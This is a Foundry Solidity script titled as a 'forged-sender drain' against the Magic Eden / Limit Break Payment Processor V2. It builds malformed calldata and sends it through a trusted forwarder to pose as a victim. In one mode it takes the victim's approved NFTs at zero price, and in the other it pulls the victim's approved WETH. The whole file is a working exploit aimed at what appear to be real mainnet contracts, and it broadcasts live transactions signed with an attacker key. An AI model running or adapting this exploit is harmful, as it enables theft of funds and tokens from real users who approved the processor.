// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import "../src/ReceiptNFT.sol";

interface IPaymentProcessorV2 {
    function getDomainSeparator() external view returns (bytes32);
    function isDefaultPaymentMethod(address) external view returns (bool);
    function masterNonces(address) external view returns (uint256);
}
interface ITrustedForwarder {
    function forwardCall(address target, bytes calldata message) external payable returns (bytes memory);
    function signer() external view returns (address);
}
interface ITrustedForwarderFactory {
    function isTrustedForwarder(address) external view returns (bool);
}
interface IERC20View {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}
interface IERC721View {
    function ownerOf(uint256) external view returns (address);
    function isApprovedForAll(address, address) external view returns (bool);
    function getApproved(uint256) external view returns (address);
}

struct Order {
    uint8 protocol;
    address maker;
    address beneficiary;
    address marketplace;
    address fallbackRoyaltyRecipient;
    address paymentMethod;
    address tokenAddress;
    uint256 tokenId;
    uint248 amount;
    uint256 itemPrice;
    uint256 nonce;
    uint256 expiration;
    uint256 marketplaceFeeNumerator;
    uint256 maxRoyaltyFeeNumerator;
    uint248 requestedFillAmount;
    uint248 minimumFillAmount;
}
struct SignatureECDSA { uint8 v; bytes32 r; bytes32 s; }
struct TokenSetProof { bytes32 rootHash; bytes32[] proof; }
struct Cosignature { address signer; address taker; uint256 expiration; uint8 v; bytes32 r; bytes32 s; }
struct FeeOnTop { address recipient; uint256 amount; }

/// @title EX-35 Magic Eden / Limit Break Payment Processor V2 forged-sender drain
/// @notice MODE=nft:  accepts a zero-price attacker offer for a victim-approved ERC721
///                    (victim is forged as taker/seller via malformed ABI offset + trusted forwarder).
///         MODE=erc20: lists an attacker-owned ReceiptNFT for sale at amountWei and forges the
///                    victim as buyer/taker, pulling victim WETH via buyListing.
/// Env:
///   PRIVATE_KEY, MODE=nft|erc20, RPC_URL (passed to forge CLI)
///   MODE=nft:   VICTIM, COLLECTION, TOKEN_ID
///   MODE=erc20: VICTIM, AMOUNT_WEI (default victim WETH balance)
///   optional: FORWARDER (default 0x5ebc...), PP (default 0x9A1D...), ORDER_NONCE (default 1),
///             EXPIRY_SECONDS (default 3600), MAX_ROYALTY_FEE (default 0), SIMULATE_ONLY=1
contract MagicEdenDrainScript is Script {
    address constant PP_DEFAULT = 0x9A1D00bEd7CD04BCDA516d721A596eb22Aac6834;
    address constant FORWARDER_DEFAULT = 0x5ebc127fae83ed5bdd91fc6a5f5767E259dF5642;
    address constant FACTORY = 0xFF0000B6c4352714cCe809000d0cd30A0E0c8DcE;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    bytes32 constant ITEM_OFFER_APPROVAL_HASH = 0xce2e9706d63e89ddf7ee16ce0508a1c3c9bd1904c582db2e647e6f4690a0bf6b;
    bytes32 constant SALE_APPROVAL_HASH = 0x938786a8256d04dc45d6d5b997005aa07c0c9e3e4925d0d6c33128d240096ebc;
    bytes4 constant SEL_ACCEPT_OFFER = 0x08fdd68e;
    bytes4 constant SEL_BUY_LISTING = 0xc32dacae;
    uint256 constant SAFE_TOKEN_ID = 0;

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        address pp = vm.envOr("PP", PP_DEFAULT);
        address forwarder = vm.envOr("FORWARDER", FORWARDER_DEFAULT);
        string memory mode = vm.envString("MODE");
        bool sim = vm.envOr("SIMULATE_ONLY", false);

        require(ITrustedForwarder(forwarder).signer() == address(0), "forwarder signer != 0");
        require(ITrustedForwarderFactory(FACTORY).isTrustedForwarder(forwarder), "forwarder not trusted");
        require(IPaymentProcessorV2(pp).isDefaultPaymentMethod(WETH), "WETH not default payment method");

        uint256 nonce = vm.envOr("ORDER_NONCE", uint256(1));
        uint256 expiry = block.timestamp + vm.envOr("EXPIRY_SECONDS", uint256(3600));
        uint256 maxRoy = vm.envOr("MAX_ROYALTY_FEE", uint256(0));
        address victim = vm.envAddress("VICTIM");
        bytes32 domainSep = IPaymentProcessorV2(pp).getDomainSeparator();

        if (sim) vm.deal(attacker, 1 ether);

        if (keccak256(bytes(mode)) == keccak256(bytes("nft"))) {
            address collection = vm.envAddress("COLLECTION");
            uint256 tokenId = vm.envUint("TOKEN_ID");
            require(IERC721View(collection).ownerOf(tokenId) == victim, "victim is not ownerOf tokenId");
            bool approved = IERC721View(collection).isApprovedForAll(victim, pp);
            if (!approved) {
                try IERC721View(collection).getApproved(tokenId) returns (address a) {
                    approved = (a == pp);
                } catch {}
            }
            require(approved, "victim has not approved PPv2 for this token/collection");
            // reject per-token tradability restrictions such as Gods Unchained isTradable(uint256)
            (bool okTradable, bytes memory retTradable) = collection.staticcall(
                abi.encodeWithSelector(bytes4(0xe27aa1d8), tokenId)
            );
            if (okTradable && retTradable.length >= 32 && uint256(bytes32(retTradable)) == 0) {
                revert("TOKEN_NOT_TRADABLE");
            }

            Order memory order = Order({
                protocol: 0,
                maker: attacker,
                beneficiary: attacker,
                marketplace: attacker,
                fallbackRoyaltyRecipient: attacker,
                paymentMethod: WETH,
                tokenAddress: collection,
                tokenId: tokenId,
                amount: 1,
                itemPrice: 0,
                nonce: nonce,
                expiration: expiry,
                marketplaceFeeNumerator: 0,
                maxRoyaltyFeeNumerator: maxRoy,
                requestedFillAmount: 0,
                minimumFillAmount: 0
            });
            bytes32 structHash = keccak256(abi.encodePacked(
                abi.encode(
                    ITEM_OFFER_APPROVAL_HASH,
                    order.protocol,
                    address(0),
                    order.maker,
                    order.beneficiary,
                    order.marketplace,
                    order.fallbackRoyaltyRecipient,
                    order.paymentMethod,
                    order.tokenAddress
                ),
                abi.encode(
                    order.tokenId,
                    order.amount,
                    order.itemPrice,
                    order.expiration,
                    order.marketplaceFeeNumerator,
                    order.nonce,
                    uint256(0)
                )
            ));
            bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSep, structHash));
            (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
            bytes memory args = abi.encode(
                false,
                order,
                SignatureECDSA(v, r, s),
                TokenSetProof(bytes32(0), new bytes32[](0)),
                Cosignature(address(0), address(0), 0, 0, bytes32(0), bytes32(0)),
                FeeOnTop(address(0), 0)
            );
            require(args.length == 1024, "bad args length");
            bytes memory message = new bytes(1124);
            bytes4 sel = SEL_ACCEPT_OFFER;
            for (uint256 i = 0; i < 4; i++) message[i] = sel[i];
            for (uint256 i = 0; i < 1024; i++) message[68 + i] = args[i];
            bytes20 v20 = bytes20(victim);
            for (uint256 i = 0; i < 20; i++) message[1092 + i] = v20[i];

            console2.log("MODE nft");
            console2.log("attacker", attacker);
            console2.log("victim", victim);
            console2.log("collection", collection);
            console2.log("tokenId", tokenId);
            console2.log("payloadLength", message.length);
            vm.startBroadcast(pk);
            ITrustedForwarder(forwarder).forwardCall(pp, message);
            vm.stopBroadcast();
        } else if (keccak256(bytes(mode)) == keccak256(bytes("erc20"))) {
            uint256 victimBal = IERC20View(WETH).balanceOf(victim);
            uint256 amountWei = vm.envOr("AMOUNT_WEI", victimBal);
            require(amountWei > 0, "amount 0");
            require(victimBal >= amountWei, "victim WETH balance too low");
            require(IERC20View(WETH).allowance(victim, pp) >= amountWei, "victim WETH allowance too low");

            // Deploy + mint attacker-owned receipt NFT + approve PPv2, then forged buyListing
            vm.startBroadcast(pk);
            ReceiptNFT receipt = new ReceiptNFT();
            receipt.mint(attacker, 1);
            receipt.setApprovalForAll(pp, true);
            vm.stopBroadcast();

            Order memory order = Order({
                protocol: 0,
                maker: attacker,
                beneficiary: attacker,
                marketplace: attacker,
                fallbackRoyaltyRecipient: attacker,
                paymentMethod: WETH,
                tokenAddress: address(receipt),
                tokenId: 1,
                amount: 1,
                itemPrice: amountWei,
                nonce: nonce,
                expiration: expiry,
                marketplaceFeeNumerator: 0,
                maxRoyaltyFeeNumerator: maxRoy,
                requestedFillAmount: 0,
                minimumFillAmount: 0
            });
            bytes32 structHash = keccak256(abi.encodePacked(
                abi.encode(
                    SALE_APPROVAL_HASH,
                    uint8(order.protocol),
                    address(0),
                    order.maker,
                    order.marketplace,
                    order.fallbackRoyaltyRecipient,
                    order.paymentMethod,
                    order.tokenAddress,
                    order.tokenId
                ),
                abi.encode(
                    order.amount,
                    order.itemPrice,
                    order.expiration,
                    order.marketplaceFeeNumerator,
                    order.maxRoyaltyFeeNumerator,
                    order.nonce,
                    uint256(0)
                )
            ));
            bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domainSep, structHash));
            (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
            bytes memory args = abi.encode(
                order,
                SignatureECDSA(v, r, s),
                Cosignature(address(0), address(0), 0, 0, bytes32(0), bytes32(0)),
                FeeOnTop(address(0), 0)
            );
            require(args.length == 864, "bad args length");
            bytes memory message = new bytes(964);
            bytes4 sel = SEL_BUY_LISTING;
            for (uint256 i = 0; i < 4; i++) message[i] = sel[i];
            for (uint256 i = 0; i < 864; i++) message[68 + i] = args[i];
            bytes20 v20 = bytes20(victim);
            for (uint256 i = 0; i < 20; i++) message[932 + i] = v20[i];

            console2.log("MODE erc20");
            console2.log("attacker", attacker);
            console2.log("victim", victim);
            console2.log("receiptNFT", address(receipt));
            console2.log("amountWei", amountWei);
            console2.log("payloadLength", message.length);
            vm.startBroadcast(pk);
            ITrustedForwarder(forwarder).forwardCall(pp, message);
            vm.stopBroadcast();
        } else {
            revert("MODE must be nft or erc20");
        }
    }
}
